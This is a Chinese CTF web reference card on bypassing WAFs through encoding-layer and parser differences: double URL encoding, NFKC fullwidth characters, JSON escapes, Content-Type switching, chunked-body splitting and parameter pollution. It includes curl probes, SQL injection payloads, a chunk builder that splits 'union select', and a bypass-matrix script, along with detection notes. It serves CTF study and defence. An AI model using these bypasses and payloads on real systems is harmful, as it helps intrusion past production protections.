---
title: "CTF Web - WAF 编码层绕过（Unicode/JSON/分块）"
categories: ["web"]
topics:
  - "URL 编码与多重解码"
  - "Unicode 归一化 NFKC"
  - "Content-Type 解析分歧"
  - "chunked 与请求走私"
  - "参数污染与重复键"
  - "WAF 解码层数探测"
signals:
  - "响应头包含 cf-ray 且状态码 403 带 cf-mitigated: challenge"
  - "响应体为 The requested URL was rejected. Please consult with your administrator（F5 拦截页）"
  - "响应头包含 x-amzn-RequestId 且状态码 403"
  - "同一请求加 %25 后从 403 变为 200"
  - "后端日志里 URL 已解码但 WAF 日志里仍是原始编码"
  - "请求带 Transfer-Encoding: chunked 时 WAF 不检测请求体"
  - "重复参数 a=1&a=2 时后端取到的值与 WAF 告警的载荷不一致"
load_when: "请求在 WAF 层被规则命中、需要逐层试探 WAF 与后端在哪一层解码或解析不一致时加载"
---

# CTF Web - WAF 编码层绕过（Unicode/JSON/分块）

> **适用版本**：nginx 1.24–1.26、Apache 2.4.5x、Tomcat 9.0/10.1、PHP 8.1–8.3、ModSecurity 3.0 + OWASP CRS 4.x；云端以 Cloudflare/AWS WAF/阿里云盾的当前托管规则为参照
> **最后更新**：2026-12-13
> **覆盖**：URL/Unicode/JSON/HTML 四类编码的逐层解码差异、Content-Type 与 body parser 的选择分歧、chunked 与请求走私、HPP、以及“WAF 解码层数 vs 后端解码层数”的探测方法与检测证据
> **参考**：RFC 9110/9112、RFC 3986、UAX #15（NFKC）、OWASP CRS、Tomcat 与 nginx 的 URI 处理文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

编码层绕过的前提是“两侧对同一段字节的解释不同”，所以先要定位分界点在哪一层：CDN、WAF、反向代理、应用服务器、框架、业务代码。

| 观察点 | 含义 | 下一步 |
| --- | --- | --- |
| 403 且响应头有 `cf-ray`、`cf-mitigated: challenge` | Cloudflare 托管规则或人机挑战，不是源站 | 换 UA/IP 无效时转编码层试探，别先打 WAF 指纹 |
| 响应体 `The requested URL was rejected. Please consult with your administrator` | F5 BIG-IP ASM 默认拒绝页 | 记录 `Support ID`，它对应后端策略命中编号，可用于二分 |
| 403 + `x-amzn-RequestId` + `x-amzn-ErrorType` | AWS WAF / ALB 拦截 | 观察是否区分 body 与 URI 命中（改 URI 编码是否放行） |
| 同一载荷加一层 `%25` 后从 403 变 200 | WAF 解码层数少于后端，双重编码是有效面 | 系统化测 1/2/3 层编码，记录每层结果 |
| WAF 日志里 URI 是 `%2e%2e%2f`、后端日志里是 `../` | 两侧解码时机不同（代理层解码、源站拿到已解码） | 把载荷放在“哪一侧解码”之后 |
| 后端 access log 的 `$request_uri` 与 `$uri` 不一致 | nginx 两种变量语义不同，日志取证的关键 | 用 `$request_uri` 看原始、`$uri` 看解码后 |
| 带 `Transfer-Encoding: chunked` 时命中率明显下降 | WAF 未缓冲/未解析分块体 | 测 TE 变体与 CL 双头，注意走私风险边界 |
| `Content-Type: application/json` 的请求体被放行但同样内容用表单被拦 | WAF 的 body parser 按 Content-Type 选择，JSON 未启用解析 | 转 JSON 键值形态，同时确认后端是否真按 JSON 解析 |
| 重复参数 `id=1&id=<payload>` 放行 | WAF 取第一个值、后端取最后一个（或反之） | 用回显差异确定“谁取第几个” |

一个必要的提醒：`403` 与 `406` 的语义不同，前者多为策略拒绝，后者多为协议/内容协商失败。把 406 当成“绕过了”是最常见的误判来源。

## 核心知识点

### URL 编码的分层解码与“谁解几次”

URL 编码发生在 URI 组件层，解码却可能发生在四五个不同位置，每处都可能多做或少做一次。

| 位置 | 行为 | 典型实现 |
| --- | --- | --- |
| CDN/WAF | 为做规则匹配，对 URI 做一次解码（部分实现只解码路径不解码查询串） | ModSecurity 的 `REQUEST_URI` 归一化、云 WAF 的归一化引擎 |
| 反向代理 | `proxy_pass` 前按 location 匹配，可能解码后再拼接 | nginx 的 `$uri`（已解码）vs `$request_uri`（原始） |
| 应用服务器 | 按规范解码一次路径与查询串 | Tomcat `UDecoder`、Apache `mod_proxy` |
| 框架 | 对参数值再做一次解码（不规范但常见） | 部分 Java 框架、旧版 PHP 应用显式 `urldecode()` |
| 业务代码 | 显式 `urldecode`/`URLDecoder.decode` | 常见于“从 URL 取回调地址”的场景 |

因此“双重编码”成立的条件很苛刻：必须有一层在 WAF 之后**再解码一次**。若只有服务器解一次，`%252e` 到了应用就是字面量 `%2e`，不会变成 `.`。判断方法很简单：在参数里放 `%2525`，看回显是 `%25`、`%` 还是 `%2525`，一次就能定位解码次数。

RFC 3986 规定的 unreserved 集合是 `ALPHA / DIGIT / "-" / "." / "_" / "~"`，这些字符的百分号编码与字面量等价，是“合法但不同形”的空间；WAF 若不归一化 unreserved，`%41`（即 `A`）就能绕过按大小写敏感写的规则。

### 非最短形式、宽字节与 NFKC 的适用窗口

这三类常被混为一谈，实际可用性完全不同，必须按版本窗口区分。

- **UTF-8 非最短形式（overlong）**：用 `%c0%ae` 表示 `.`、`%c0%af` 表示 `/`。这在 2000–2001 年的 IIS 上是真实可利用面，现代解析器一律拒绝非法 UTF-8 序列：Tomcat 的 `UDecoder` 直接抛 `Invalid %-encoding`，nginx 返回 400。更关键的是，PHP 的 `urldecode()` 是**字节级**的，`%c0%ae` 解出来就是两个字节 `0xC0 0xAE`，在 ext4 上是一个合法但无关的文件名字节，不会折叠成 `.`。**结论：现役失效，只作教学案例。**
- **宽字节（GBK）**：`%df%27` 在 GBK 语境下被解析成一个双字节汉字（`0xDF5C` 类），从而“吃掉”原本用于转义的 `0x5C`。成立条件三者缺一不可：连接字符集是 GBK、转义函数是字节级（`addslashes`/旧 `mysql_real_escape_string`）、且应用没有先做 UTF-8 校验。PHP 7.0 已移除 `mysql_*` 扩展，现代栈需要显式 `mysqli_set_charset('gbk')` 才可能复现，属于**条件可用**且极易被 CRS 的 `942100` 系列规则命中。
- **NFKC 归一化**：把兼容字符折叠成等价形式，`；`(U+FF1B)→`;`、`＜`(U+FF1C)→`<`、`．`→`.`、`ſ`(U+017F)→`s`、`K`(U+212A)→`K`。它在 Java 的 `Normalizer.normalize(s, NFKC)`、Python 的 `unicodedata.normalize`、.NET 的 `String.Normalize` 里才会发生，**不是** HTTP 栈的默认行为。所以只有当业务代码显式归一化（常见于用户名、搜索词、国际化输入）时，全角字符才能穿透 WAF 的 ASCII 正则、在应用层变成半角。

必须写明的边界：NFKC 是**单向折叠且幂等**的，`；`→`;` 之后不会再变回去；而 WAF 若在归一化之前匹配，看到的就是全角字节，规则里的 `;` 永远不命中。这就是“NFKC 绕过”的完整机制，不需要任何特殊版本。

### Content-Type 与 body parser 的选择分歧

WAF 与后端各自按 `Content-Type` 选解析器，选到不同解析器时，同一段字节会被切成不同的字段。

| Content-Type | WAF 常见行为 | 后端常见行为 | 差异面 |
| --- | --- | --- | --- |
| `application/x-www-form-urlencoded` | 解析键值并检测 | PHP 填充 `$_POST`；Java 走 `getParameter` | 分隔符与 `+`/`%20` 的解释 |
| `multipart/form-data` | 按 boundary 解析（部分只做整体正则） | 严格按 RFC 7578 解析 | boundary 引号、分号填充、`name` 尾随空格 |
| `application/json` | 未启用 JSON 解析时只做原始字符串匹配 | 框架按 JSON 反序列化 | `\uXXXX` 转义、深层嵌套、重复键 |
| `text/plain` | 多数不解析 body | 部分框架仍读 `php://input` 自行解析 | 完全绕过 body 规则 |
| `application/xml` | 可能做 XXE 检测 | 反序列化/解析实体 | 命名空间、CDATA、实体编码 |

最实用的一条：PHP 只在 `application/x-www-form-urlencoded` 与 `multipart/form-data` 时填 `$_POST`，`application/json` 下 `$_POST` 为空，业务若要读 JSON 必须自己读 `php://input`。这意味着“WAF 按 JSON 解析、后端按 `php://input` 原文处理”的组合下，WAF 看到的是结构化字段，后端看到的是原始字节，两者的差异就是可利用空间。

ModSecurity 侧的硬细节：默认不解析 JSON body，需要显式 `ctl:requestBodyProcessor=JSON`（或规则里按 `Content-Type` 触发），否则 `REQUEST_BODY` 只有原始串，针对字段名的规则全部失效。

### chunked、TE 混淆与请求走私的边界

分块传输的问题不在编码，而在“谁负责把块拼回去”。

- `Transfer-Encoding: chunked` 表示 body 是分块的，每块格式为 `长度\r\n数据\r\n`，以 `0\r\n\r\n` 结束；块扩展 `;name=value` 是合法的，常被用来塞入被 WAF 忽略的内容。
- 若同时出现 `Content-Length` 与 `Transfer-Encoding`，RFC 9112 要求忽略 CL 并以 TE 为准；但历史上大量代理优先用 CL，这就是 CL.TE / TE.CL 走私的根因。走私的判定标准是“前端与后端对 body 边界的理解不同”，而不是“能否塞入特殊字符”。
- `Transfer-Encoding: xchunked` 这类**拼写变体**：前端不认识就回退到 CL，后端认识就按分块读，边界被拉长。这是 2020 年一批 CDN 与源站组合的真实问题面。
- 5xx/400 的差异是最快的判据：同一请求在只改 TE 拼写后从 400 变 200，说明两侧对 TE 的识别不一致，此时**不要继续加深利用**，只记录边界。
- HTTP/2 里没有 chunked，`content-length` 是普通头，h2→h1 降级时的边界重算才是新的走私面，那属于 `web-waf-bypass-http2-http3` 的范围。

CTF 场景下最常用的是“WAF 不看 chunked body”：把载荷拆进块扩展或跨块边界，WAF 的原始串匹配因为插入了 `\r\n<len>\r\n` 而失配，后端拼回来后语义完整。验证方法是看后端回显是否等于“拼接后的载荷”。

### 参数污染、重复键与分隔符

同一份“键值对”在不同解析器下能切出完全不同的结构，这是最廉价也最稳的绕过面。

| 输入 | PHP `$_GET` | Java `getParameter` | Node `qs` | Python `parse_qs` |
| --- | --- | --- | --- | --- |
| `a=1&a=2` | `2`（后者覆盖） | `1`（取首个） | `['1','2']` | `['1','2']` |
| `a[]=1&a[]=2` | 数组 | 字面量 `[]` 保留 | 数组 | 字面量 |
| `a=1;b=2` | 取决于 `arg_separator.input`（默认仅 `&`） | 首段整体 | 整串 | 整串 |
| `a=1%00b=2` | 值里含 NUL | 值里含 NUL | 值里含 NUL | 值里含 NUL |

因此判定“谁取第几个值”只需要一个回显点：发 `x=AAA&x=BBB`，看业务用了哪个。WAF 通常只检测第一处或最后一处出现，另一处就是空档。`arg_separator.input` 在 PHP 里默认是 `&`，只有显式配成 `;&` 时 `a=1;b=2` 才会被切成两个参数——这条一定要实测，不要照抄旧文章。

## 攻击链与解题流程

### Step 1 判定拦截层与归一化行为
**目的**：区分“CDN/WAF 规则命中”“源站拒绝”“应用报错”，并确定 URI 被解了几次码。

**命令**：

```bash
# 三层对照：原始、单次编码、双重编码的同一语义载荷
for q in "..%2f" "..%252f" "..%25252f"; do
  printf '%-12s %s\n' "$q" "$(curl -s -o /dev/null -w '%{http_code}' "http://target/a?p=$q")"
done
# 看响应头认出拦截方
curl -sSI "http://target/a?p=%27" | grep -Ei 'cf-ray|server|x-amzn|x-sucuri|401|403'
```

**失败分支**：三者都 403 → 不是编码层问题，转 `web-waf-fingerprint-bypass` 的指纹与规则面；三者都 200 但业务报错 → 拦截在应用层，转参数污染；只有单次编码 403 → 后端只解一次，双重编码无意义，改查 `Content-Type` 与 body 面。

### Step 2 探测解码层数与 body 解析器
**目的**：用回显精确量出“WAF 解几次、后端解几次、业务再解几次”。

**命令**：

```bash
# %2525 在每一层解码后形态不同，通过回显反推层数
curl -sS "http://target/echo?x=%2525"   # 期望回显 %25 / % / %2525 三选一
# body 解析器探测：同一载荷换三种 Content-Type
payload='{"q":"1 union select 1"}'
for ct in 'application/json' 'application/x-www-form-urlencoded' 'text/plain'; do
  printf '%-40s %s\n' "$ct" \
    "$(curl -s -o /dev/null -w '%{http_code}' -H "Content-Type: $ct" --data "$payload" http://target/api)"
done
```

**失败分支**：回显为空 → 无回显通道，改用时间差（`sleep` 是否被允许）或二次请求比对；三种 Content-Type 结果一致 → 说明 WAF 只做 URI 与原始串匹配，改走 path 编码；某一种 200 而其余 403 → 该 Content-Type 未被解析，是主攻面。

### Step 3 选择编码层并构造载荷
**目的**：在“解码差异”最大的那一层做变形，保证 WAF 看到的字节与后端执行时的字节不同。

**命令**：

```bash
python - <<'PY'
import json, urllib.parse
raw = "' or 1=1-- -"                       # 语义目标，具体内容按题目调整
# 变体 A：JSON 的 \uXXXX（WAF 若不启用 JSON 解析则看到的是 \uXXXX 字面量）
a = json.dumps({"q": raw}).replace("'", "\\u0027")
# 变体 B：URL 双重编码（仅在业务层再解一次时有效）
b = urllib.parse.quote(urllib.parse.quote(raw, safe=""), safe="")
# 变体 C：全角字符（仅在业务做 NFKC 时有效）
table = str.maketrans({";": "；", "<": "＜", "'": "＇"})
c = raw.translate(table)
print("A", a); print("B", b); print("C", c)
PY
```

**失败分支**：A 通过但业务报 JSON 解析错 → 后端没按 JSON 解析，改表单；B 通过但入库是字面量 `%xx` → 没有二次解码，作废；C 原样存进库 → 没有 NFKC，作废，改宽字节或分隔符面。

### Step 4 处理 body 边界（chunked / multipart）
**目的**：让 WAF 的 body 读取与后端的拼接结果不一致，同时不破坏后端语义。

**命令**：

```bash
# chunked：用块边界切断被规则匹配的关键字
python - <<'PY' > body.bin
import sys
parts = [b"q=1 uni", b"on sel", b"ect 1-- -"]
sys.stdout.buffer.write(b"".join(b"%x\r\n%s\r\n" % (len(p), p) for p in parts) + b"0\r\n\r\n")
PY
curl -s -o /dev/null -w '%{http_code}\n' -H 'Transfer-Encoding: chunked' \
     -H 'Content-Type: application/x-www-form-urlencoded' --data-binary @body.bin http://target/q
```

**失败分支**：返回 400 且 body 含 `chunked` 字样 → 后端不认分块（HTTP/1.0 或代理已缓冲），改 multipart；返回 200 但业务未收到参数 → WAF 缓冲后重写 body，改块扩展；若观察到两个请求互相污染，立即停止（已触及走私边界）。

### Step 5 检测侧对照与回归
**目的**：确认绕过后留下的日志差异，判断是否需要收敛手法。

**命令**：

```bash
# 同时看 WAF 侧与后端侧对同一次请求的记录
tail -50 /var/log/nginx/access.log | awk '{print $7}' | head    # $request_uri 原始
tail -50 /var/log/nginx/access.log | awk '{print $9}' | sort | uniq -c
# ModSecurity 审计日志里的原始请求与 body 段
grep -A5 -- '--H--' /var/log/modsec_audit.log | tail -40
```

**失败分支**：两侧日志都对同一请求记录了完整解码后的载荷 → 归一化一致，编码层无空档，转参数污染或语义层；后端日志里 `%25` 出现两次 → 说明存在二次解码，双重编码可用且稳定。

## 常见变体与绕过

1. **双重 URL 编码**：适用于业务层显式 `urldecode` 的场景；差异是只在“多解一次”时有效，单解栈下完全无效且会污染数据。
2. **JSON `\uXXXX` 转义**：适用于 WAF 未启用 JSON body 解析；差异是转义后的串对规则是“无关键字的普通文本”，后端反序列化后还原。
3. **全角字符 + NFKC**：适用于业务对输入做 `Normalizer.normalize(s, NFKC)`；差异是 WAF 看到的是多字节 UTF-8，规则里的 ASCII 元字符不命中。
4. **multipart boundary 变体**：`boundary` 加引号、加尾随空格、用超长 boundary；差异是 WAF 的分割失败而后端按 RFC 7578 成功，字段被完整投递。
5. **`name` 属性重复**：同一个 multipart 表单里两个同名 part，WAF 取第一个、后端取最后一个；差异是不需要任何编码变换。
6. **Content-Type 降级为 `text/plain`**：适用于后端读 `php://input` 自行解析；差异是多数 WAF 直接跳过 body 检测，代价是业务必须能解析原始体。
7. **chunked 块扩展夹带**：把关键字拆进 `;ext=` 或跨块边界；差异是 WAF 的原始串匹配因插入 `\r\n` 失配，后端拼接后语义完整。
8. **`Transfer-Encoding` 拼写变体**：`xchunked`、`chunked, identity` 等；差异是两侧识别不一致会直接触及走私边界，只在确认安全的实验环境里做。
9. **重复参数污染**：`id=1&id=<payload>`；差异是 WAF 取首个、后端取末个（PHP）或反之（Java），一个回显点即可定向。
10. **HTML 实体编码**：`&#x27;`、`&#39;`；差异是只在业务调用 `html_entity_decode` 后才还原，WAF 若不做实体解码则看的是字面量。
11. **NUL 截断**：值里塞 `%00`；差异是 PHP 8 的字符串函数已不再截断，但部分 C 扩展与数据库层仍会，属于条件可用。
12. **大小写与 `+` 号**：`%2B` 与 `+` 在表单里语义不同（`+` 是空格）；差异是 WAF 与后端对 `+` 的解释不一致时，参数值被改写。

## 工具与脚本模板

| 工具 | 用途 | 关键参数 |
| --- | --- | --- |
| `curl --path-as-is` | 阻止 curl 自行归一化 `../`，看原始字节的响应 | `curl --path-as-is 'http://t/a/../b'` |
| `curl -H 'Transfer-Encoding: chunked'` | 手动控制分块与头部顺序 | `--data-binary @body.bin -H 'Transfer-Encoding: chunked'` |
| `ffuf` | 批量试编码变体，按状态码分桶 | `ffuf -u 'http://t/a?p=FUZZ' -w enc.txt -mc all -fr 'blocked'` |
| `Burp Suite`（Repeater/Intruder） | 手改 Content-Type 与 body 字节 | Repeater 里关掉 “Update Content-Length” |
| `mitmproxy` | 脚本化改写请求，做编码矩阵 | `mitmproxy -s rewrite.py` |
| `httpx`（ProjectDiscovery） | 批量探目标支持的协议与 TE 行为 | `httpx -u http://t -path /a -mc 200,403` |
| `smuggler` | 自动化的 CL/TE 边界探测 | `python smuggler.py -u http://t/` |
| `param-miner` | 发现隐藏参数与参数污染点 | Burp 扩展，开 `Detect duplicate parameters` |
| `iconv` | GBK/UTF-8 互转，验证宽字节 | `printf '%df%27' \| xxd -r -p \| iconv -f GBK -t UTF-8` |
| `python urllib.parse` | 生成任意层数的编码变体 | `quote(quote(s, safe=''), safe='')` |
| `jq` | 校验 JSON 变形后仍能被解析 | `jq -c . payload.json` |
| `tcpdump`/`ngrep` | 抓原始请求，确认实际发出的字节 | `ngrep -W byline -d any 'union' port 80` |
| `ModSecurity` 审计日志 | 对照 WAF 看到的解码结果 | `grep -- '--B--' /var/log/modsec_audit.log` |

可复制的探测脚本（输入一个目标与一个语义载荷，输出编码矩阵的通过情况）：

```python
#!/usr/bin/env python3
# enc_matrix.py —— 编码层绕过矩阵探测
# 输入：--url 目标；--param 参数名；--payload 语义载荷（默认一个无害的引号）
# 输出：每行 "变体<TAB>状态码<TAB>长度"，用于快速定位"哪一层解码不一致"
import argparse, json, urllib.parse, urllib.request, urllib.error

def variants(raw: str):
    """按"WAF 看到的字节"与"后端执行时的字节"是否不同，构造候选变体"""
    yield "plain", raw
    yield "url1", urllib.parse.quote(raw, safe="")
    yield "url2", urllib.parse.quote(urllib.parse.quote(raw, safe=""), safe="")
    yield "url3", urllib.parse.quote(urllib.parse.quote(urllib.parse.quote(raw, safe=""), safe=""), safe="")
    # JSON 的 \uXXXX：只对 ASCII 可打印字符做转义，保留结构
    yield "json_u", "".join("\\u%04x" % ord(c) if ord(c) < 128 else c for c in raw)
    # 全角：仅在业务做 NFKC 时才会还原
    yield "fullwidth", raw.translate(str.maketrans({";": "；", "<": "＜", ">": "＞", "'": "＇", '"': "＂"}))
    # 双重百分号：用来数解码层数
    yield "pct25", "%2525"

def send(url, param, value, timeout=8):
    q = urllib.parse.urlencode({param: value})
    req = urllib.request.Request(url + "?" + q, headers={"User-Agent": "enc-matrix/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, len(r.read())
    except urllib.error.HTTPError as e:
        return e.code, len(e.read() or b"")
    except Exception as e:            # 连接层失败与策略拒绝要分开看
        return "ERR", str(e)[:40]

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True)
    ap.add_argument("--param", default="q")
    ap.add_argument("--payload", default="' union select 1-- -")
    args = ap.parse_args()
    for name, val in variants(args.payload):
        code, size = send(args.url, args.param, val)
        print(f"{name}\t{code}\t{size}")
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 把 406 当成“绕过成功” | 状态码不是 403 就以为通过 | 看 body 与 `Content-Type`，406 是协商失败不是策略放行 |
| 无条件相信双重编码 | 加了 `%25` 仍被拦，或数据被写成 `%2e%2e` | 用 `%2525` 回显测层数，一层栈下双重编码必然无效 |
| 以为 overlong UTF-8 现役可用 | `%c0%ae` 返回 400 或原样入库 | `curl --path-as-is 'http://t/%c0%ae%c0%ae/'` 看状态码 |
| 以为 NFKC 是 HTTP 层行为 | 全角字符原样存储，没变成半角 | 发给一个会回显的接口，看返回的是 `；` 还是 `;` |
| 忽略 `arg_separator.input` | `a=1;b=2` 只解析出一个参数 | `php -i \| grep arg_separator`，默认只有 `&` |
| 把 chunked 当“一定能过” | 400 且 body 提示 `chunked` 不支持 | 先发一个合法的两块请求，确认后端支持分块再变形 |
| 忽略 WAF 只做 URI 匹配 | 改 body 编码毫无效果 | 只改 URI 编码做对照，若结果变化说明命中点在路径 |
| 重复参数不分方向 | 改了顺序仍被拦 | 先测 `id=1&id=2` 的回显，确定后端取首还是取末 |

## 进阶方向

1. **解析器差异的形式化**：把 nginx/Tomcat/Spring/Node 的 URI 与 body 解析行为做成对照表，逐条用 RFC 9110/9112 的措辞定位偏差；读 WHATWG URL 标准与各实现源码。
2. **HTTP/2 降级面的边界重算**：研究 h2→h1 转换时 `content-length` 与伪头的处理差异，参考 2021 年 HTTP/2 desync 系列研究的方法论。
3. **Unicode 归一化的攻击面**：把 NFKC/NFD/NFKC_Casefold 的折叠表导出来，找出“折叠后等于危险 ASCII 元字符”的全部码位，做成 fuzz 字典。
4. **云 WAF 的归一化顺序**：用带时间戳的探针请求，比较同一载荷在不同 CDN 之后的命中差异，反推其解码与归一化顺序。
5. **检测侧的对齐工程**：在 ModSecurity 里同时记录原始与解码后的 body，建立“两侧不一致”的告警，而不是只加规则。

## 参考来源

- [RFC 9110: HTTP Semantics](https://httpwg.org/specs/rfc9110.html) （访问于 2026-12-13）
- [RFC 9112: HTTP/1.1（Transfer-Encoding 与消息边界）](https://httpwg.org/specs/rfc9112.html) （访问于 2026-12-13）
- [RFC 3986: Uniform Resource Identifier (URI)](https://www.rfc-editor.org/rfc/rfc3986) （访问于 2026-12-13）
- [UAX #15: Unicode Normalization Forms](https://unicode.org/reports/tr15/) （访问于 2026-12-13）
- [OWASP ModSecurity Core Rule Set](https://github.com/coreruleset/coreruleset) （访问于 2026-12-13）
- [Apache Tomcat 10.1 - HTTP Connector 配置（rejectIllegalHeader 等）](https://tomcat.apache.org/tomcat-10.1-doc/config/http.html) （访问于 2026-12-13）
- [nginx: ngx_http_core_module（$uri 与 $request_uri）](https://nginx.org/en/docs/http/ngx_http_core_module.html) （访问于 2026-12-13）
- [PHP: core php.ini directives（arg_separator.input）](https://www.php.net/manual/en/ini.core.php) （访问于 2026-12-13）
- [PortSwigger Research: HTTP/2 与请求走私系列](https://portswigger.net/research/http2) （访问于 2026-12-13）
